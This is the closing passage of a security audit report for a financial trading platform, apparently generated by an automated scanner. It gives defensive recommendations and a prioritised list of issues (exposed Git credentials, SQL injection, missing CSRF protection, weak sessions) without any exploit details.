9. ✅ HTTPS enforcement in production
10. ✅ Proper error handling (no stack traces in responses)

---

## 📞 RECOMMENDATIONS

As this is a **financial trading platform**, I strongly recommend:

1. **Hire a security firm** for full penetration test
2. **Get SOC 2 Type II certification** if handling customer funds
3. **Implement bug bounty program** to crowdsource security testing
4. **Add WAF** (Web Application Firewall) like Cloudflare
5. **Implement DDoS protection** for availability
6. **Add fraud detection** for unusual trading patterns
7. **Get cyber insurance** covering security incidents
8. **Review with legal team** regarding SEC/FINRA compliance

---

## 📝 FINAL NOTES

This platform is in **decent security shape** but has **6 critical vulnerabilities** that need immediate attention.

The most urgent issues are:
1. **Exposed credentials in Git** → Rotate NOW
2. **SQL injection** → Fix NOW  
3. **Missing CSRF protection** → Add this week
4. **Weak session management** → Fix this week

Given this is a financial application handling real trading API keys and money, **security should be a top priority**.

**Recommendation:** Fix all CRITICAL issues before next production deployment.

---

*End of Security Audit Report*
*Generated: 2026-02-22*
*Audited by: v0 Security Scanner*
